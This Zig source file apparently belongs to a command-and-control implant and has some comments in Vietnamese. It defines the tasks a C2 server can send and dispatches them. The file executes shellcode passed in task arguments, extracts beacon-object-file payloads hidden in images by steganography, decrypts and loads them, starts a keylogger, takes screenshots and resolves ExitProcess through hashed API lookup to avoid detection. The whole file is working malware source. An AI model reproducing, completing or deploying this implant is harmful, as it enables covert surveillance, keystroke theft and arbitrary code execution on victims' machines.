const std = @import("std");
const root = @import("../root.zig");
const dbg = root.common.dbg;
const injector = root.core.injector;
const coff_loader = root.core.coff_loader;
const crypto = root.storage.crypto;
const stegano = root.storage.stegano;

pub const TaskId = enum(u8) {
    // Agent Control (0x01 - 0x0F)
    SYS_SLEEP = 0x01,
    SYS_DIE = 0x02,
    SYS_INFO = 0x03,

    // Process (0x10 - 0x1F)
    PROC_LIST = 0x10,
    PROC_KILL = 0x11,
    PROC_SPAWN = 0x12,

    // File System (0x20 - 0x2F)
    FS_LS = 0x20,
    FS_DOWNLOAD = 0x21,
    FS_UPLOAD = 0x22,

    // Injection & Tasking (0x30 - 0x3F)
    INJ_SHELLCODE = 0x30,
    INJ_REMOTE = 0x31,
    INJ_BOF = 0x32,

    // Post-Exploitation (0x40 - 0x4F)
    PEX_SCREENSHOT = 0x40,
    PEX_KEYLOG = 0x41,
    
    _, // Catch-all cho các task chưa định nghĩa
};

/// Cấu trúc của một gói tin Task nhận được từ C2
/// [1 byte Magic][1 byte Task ID][4 bytes Arg Len][N bytes Args...]
pub const TaskPacket = struct {
    task_id: TaskId,
    args: []const u8,
};

pub fn DispatchTask(allocator: std.mem.Allocator, packet: TaskPacket) void {
    switch (packet.task_id) {
        .INJ_SHELLCODE => dbg("Dispatching Task: INJ_SHELLCODE (Args len: {d})", .{packet.args.len}),
        .INJ_BOF => dbg("Dispatching Task: INJ_BOF (Args len: {d})", .{packet.args.len}),
        .SYS_DIE => dbg("Dispatching Task: SYS_DIE (Args len: {d})", .{packet.args.len}),
        .SYS_INFO => dbg("Dispatching Task: SYS_INFO (Args len: {d})", .{packet.args.len}),
        .PROC_LIST => dbg("Dispatching Task: PROC_LIST (Args len: {d})", .{packet.args.len}),
        .PEX_KEYLOG => dbg("Dispatching Task: PEX_KEYLOG (Args len: {d})", .{packet.args.len}),
        else => dbg("Dispatching Task: UNKNOWN (0x{X}) (Args len: {d})", .{ @intFromEnum(packet.task_id), packet.args.len }),
    }

    switch (packet.task_id) {
        .PROC_LIST => {
            root.core.processes.listProcesses(allocator) catch |err| {
                dbg("Process listing failed: {any}", .{err});
            };
        },
        .PEX_SCREENSHOT => {
            root.core.spy.takeScreenshot() catch |err| {
                dbg("Screen capture failed: {any}", .{err});
            };
        },
        .PEX_KEYLOG => {
            dbg("Starting Keylogger Surveillance...", .{});
            // Parse duration from args (simplistic parse)
            var duration: u32 = 30; // Default 30s
            if (packet.args.len > 0) {
                duration = std.fmt.parseInt(u32, packet.args, 10) catch 30;
            }
            
            root.core.spy.startKeylogger(allocator, duration) catch |err| {
                dbg("Keylogger failed: {any}", .{err});
            };
        },
        .INJ_SHELLCODE => {
            // Thực thi shellcode trực tiếp từ tham số
            injector.executeViaHeap(packet.args);
        },
        .INJ_BOF => {
            dbg("Processing BOF Payload...", .{});
            
            // 1. Kiểm tra xem payload có ẩn trong ảnh (Steganography) không
            var bof_encrypted_data: []const u8 = packet.args;
            if (stegano.ExtractFromImage(packet.args)) |extracted| {
                dbg("Extracted BOF payload from steganographic carrier.", .{});
                bof_encrypted_data = extracted;
            } else {
                dbg("Treating payload as direct encrypted BOF.", .{});
            }

            // 2. Giải mã Time-based và kiểm tra Integrity
            if (crypto.decryptBofPayload(allocator, bof_encrypted_data)) |decrypted_bof| {
                defer allocator.free(decrypted_bof);
                
                // 3. Nạp và thực thi BOF
                coff_loader.LoadAndExecuteBOF(allocator, decrypted_bof) catch |err| {
                    dbg("Failed to load and execute BOF: {any}", .{err});
                };
            } else |err| {
                dbg("Failed to decrypt BOF payload: {any}", .{err});
            }
        },
        .SYS_DIE => {
            dbg("Termination command received. Unloading...", .{});
            const pEP: *const fn (u32) callconv(root.common.WINAPI) noreturn = @ptrCast(root.api.resolver.resolveAPI(root.api.resolver.H_KERNEL32, root.api.resolver.additiveHash("ExitProcess")) orelse return);
            pEP(0);
        },
        .SYS_INFO => {
            // Logic thu thập thông tin và gửi trả lại C2
            dbg("Collecting system info...", .{});
        },
        else => {
            dbg("Task type {X} not implemented yet.", .{@intFromEnum(packet.task_id)});
        },
    }
}
